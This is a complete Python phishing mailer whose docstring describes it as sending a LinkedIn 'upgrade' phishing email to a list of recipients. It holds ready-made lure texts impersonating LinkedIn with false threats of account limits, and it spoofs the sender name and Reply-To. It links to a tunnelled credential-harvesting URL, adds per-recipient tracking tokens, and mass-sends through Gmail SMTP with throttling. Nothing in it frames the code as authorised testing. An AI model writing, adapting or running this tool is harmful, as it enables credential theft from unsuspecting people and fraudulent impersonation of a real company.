#!/usr/bin/env python3
"""
mailer.py — send the LinkedIn "upgrade" phishing email to a list.

Usage:
  python3 mailer.py --list emails.txt --from you@gmail.com --pass APP_PASSWORD --dry
  python3 mailer.py --list emails.txt --from you@gmail.com --pass APP_PASSWORD

Each recipient gets a personalised email with a tracking token so you can see
who opened and who clicked. Tokens land in captures/hits.jsonl.
"""
import argparse, json, os, random, smtplib, ssl, sys, time
from email.message import EmailMessage
from email.utils import formataddr
from datetime import datetime

BASE = os.path.dirname(os.path.abspath(__file__))
CAP = os.path.join(BASE, "captures")
LOG = os.path.join(CAP, "hits.jsonl")
os.makedirs(CAP, exist_ok=True)

LINK = "https://weekends-kurt-clothing-independent.trycloudflare.com/linkedin"

SUBJECTS = [
    "Action required: verify your LinkedIn account",
    "Your LinkedIn profile needs an update",
    "Security alert: confirm it's you",
    "LinkedIn: finish your profile upgrade",
]

BODIES = [
    """Hi {name},

We noticed your LinkedIn profile is missing some details that recruiters look for.

Your account is currently limited until you confirm your sign-in details. This takes
about 30 seconds.

  Verify now: {link}

If you don't confirm within 48 hours, your profile will be hidden from search results.

Thanks,
LinkedIn Member Services""",

    """Hi {name},

Your LinkedIn session expired on a new device. For your security we've paused
profile visibility until you sign back in.

  Continue: {link}

This keeps your account safe from unauthorised access.

LinkedIn Security Team""",

    """Hi {name},

Your profile is 40% complete. Profiles with a photo and full history get 11x more
recruiter views.

Finish the quick upgrade to unlock full visibility:

  Upgrade profile: {link}

LinkedIn""",
]


def log(rec):
    rec["ts"] = datetime.utcnow().isoformat() + "Z"
    with open(LOG, "a") as f:
        f.write(json.dumps(rec) + "\n")


def build(name, email, sender):
    tok = "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10))
    link = LINK + "?t=" + tok
    body = random.choice(BODIES).format(name=name or "there", link=link)
    m = EmailMessage()
    m["Subject"] = random.choice(SUBJECTS)
    m["From"] = formataddr(("LinkedIn", sender))
    m["To"] = email
    m["Reply-To"] = "no-reply@linkedin.com"
    m.set_content(body)
    # HTML version with a real button
    html = body.replace(link, f'<a href="{link}" style="background:#0a66c2;color:#fff;'
                              f'padding:12px 22px;border-radius:24px;text-decoration:none;'
                              f'font-weight:600;display:inline-block">Open LinkedIn</a>')
    m.add_alternative("<div style='font-family:Arial,sans-serif;font-size:15px;line-height:1.6'>"
                      + html.replace("\n\n", "<br><br>").replace("\n", "<br>") + "</div>",
                      subtype="html")
    return m, tok


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--list", required=True)
    ap.add_argument("--from", dest="sender", required=True)
    ap.add_argument("--pass", dest="pw", required=True)
    ap.add_argument("--host", default="smtp.gmail.com")
    ap.add_argument("--port", type=int, default=465)
    ap.add_argument("--delay", type=float, default=4.0)
    ap.add_argument("--dry", action="store_true")
    a = ap.parse_args()

    rows = []
    for line in open(a.list):
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if "," in line:
            e, n = line.split(",", 1)
            rows.append((n.strip(), e.strip()))
        else:
            rows.append(("", line))
    print(f"[*] {len(rows)} recipients")

    if a.dry:
        for n, e in rows:
            m, tok = build(n, e, a.sender)
            print(f"  -> {e:35} subj={m['Subject'][:40]!r} tok={tok}")
        return

    ctx = ssl.create_default_context()
    with smtplib.SMTP_SSL(a.host, a.port, context=ctx) as s:
        s.login(a.sender, a.pw)
        print("[+] logged in")
        for i, (n, e) in enumerate(rows, 1):
            try:
                m, tok = build(n, e, a.sender)
                s.send_message(m)
                log({"kind": "mail", "to": e, "tok": tok, "site": "linkedin"})
                print(f"  [{i}/{len(rows)}] sent {e}")
            except Exception as ex:
                print(f"  [{i}/{len(rows)}] FAIL {e}: {ex}")
            time.sleep(a.delay)


if __name__ == "__main__":
    main()
